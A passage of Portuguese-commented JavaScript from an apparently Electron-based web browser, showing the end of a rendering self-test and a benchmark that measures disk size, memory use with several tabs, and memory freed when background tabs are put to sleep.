    seguranca.define(true);   // o resto da rodada (e o proximo teste) volta a ficar com a trava ligada

    // capturePage falha de vez em quando com a janela coberta ("UnknownVizError"): tenta de novo; o print da janela inteira e opcional
    const captura = async wc => { for (let n = 0; n < 5; n++) { try { return await wc.capturePage(); } catch { await espera(500); } } return null; };
    const img = await captura(win.webContents);
    if (img) fs.writeFileSync(path.join(__dirname, "selftest.png"), img.toPNG());
    const pag = await captura(abaAtiva().view.webContents);
    const bmp = pag ? pag.toBitmap() : Buffer.alloc(0), cores = new Set();
    for (let i = 0; i < bmp.length; i += 28) cores.add((bmp[i] << 16) | (bmp[i + 1] << 8) | bmp[i + 2]);
    ok("a pagina e de fato desenhada (varias cores)", cores.size > 10, `${cores.size} cores`);
    const todos = checks.every(Boolean);
    sai(todos ? 0 : 1, todos ? "OK" : "FALHOU");
  } catch (e) { fs.writeFileSync(aj, ajOrig); fs.writeFileSync(css, cssOrig); sai(1, "FALHOU: " + e.message + "\n" + String(e.stack).split("\n").slice(0, 6).join("\n")); }
}

// `npm run medir`: numero de verdade, igual no macOS, Windows e Linux (usa app.getAppMetrics, nao `ps`). Tambem prova que dormir aba libera memoria.
//   npm run medir -- --limite-mb 600   -> sai com erro se 1 aba ocupar mais que isso (para o CI barrar regressao de peso)
function tamanhoPasta(dir) {   // bytes; ignora links simbolicos para nao contar duas vezes
  let t = 0;
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    const p = path.join(dir, e.name);
    if (e.isSymbolicLink()) continue;
    t += e.isDirectory() ? tamanhoPasta(p) : fs.statSync(p).size;
  }
  return t;
}
const memoriaMB = () => app.getAppMetrics().reduce((s, p) => s + p.memory.workingSetSize, 0) / 1024;   // KB -> MB (conta memoria compartilhada mais de uma vez: serve para comparar, nao como valor exato)
async function medir() {
  const sai = (c, m) => { console.log(m); app.exit(c); };
  try {
    const i = process.argv.indexOf("--limite-mb"), limite = i > 0 ? Number(process.argv[i + 1]) : null;
    const raiz = MAC ? path.resolve(process.execPath, "../../..") : path.dirname(process.execPath);
    const disco = tamanhoPasta(raiz) / 1048576;
    await espera(5000);
    const m1 = memoriaMB();
    for (const u of ["example.com", "example.org", "example.net", "iana.org", "wikipedia.org"]) { novaAba(u); await espera(2500); }
    await espera(3000);
    const m6 = memoriaMB();
    const velho = cfg.ajustes; cfg.ajustes = { ...cfg.ajustes, dormir_apos_min: 0.001 };   // 60 ms: dorme tudo que nao e a aba ativa
    await espera(7000);
    cfg.ajustes = velho;
    const dormindo = abas.filter(a => a.dormindo).length, m6d = memoriaMB();
    const alvo = abas.find(a => a.dormindo), urlAntes = alvo?.url;
    if (alvo) ativaAba(alvo.id);
    await espera(4000);
    const acordou = !!alvo && !alvo.dormindo && alvo.view && !alvo.view.webContents.isDestroyed() && alvo.url === urlAntes;
    console.log(`\nMedida (${process.platform}, Electron ${process.versions.electron}, Chromium ${process.versions.chrome})`);
    console.log(`  instalado em disco:      ${disco.toFixed(0)} MB`);
    console.log(`  1 aba:                   ${m1.toFixed(0)} MB`);
    console.log(`  6 abas abertas:          ${m6.toFixed(0)} MB`);
    console.log(`  6 abas, ${dormindo} dormindo:      ${m6d.toFixed(0)} MB  (${(100 * (m6 - m6d) / m6).toFixed(0)}% a menos)`);
    console.log(`  aba dormindo acordou na mesma pagina: ${acordou}`);
    const ok = dormindo === 5 && m6d < m6 && acordou && (limite === null || m1 <= limite);
    sai(ok ? 0 : 1, ok ? "OK" : `FALHOU (dormindo=${dormindo}, memoria caiu=${m6d < m6}, acordou=${acordou}${limite !== null ? `, 1 aba=${m1.toFixed(0)}MB limite=${limite}MB` : ""})`);
  } catch (e) { sai(1, "FALHOU: " + e.message); }
}
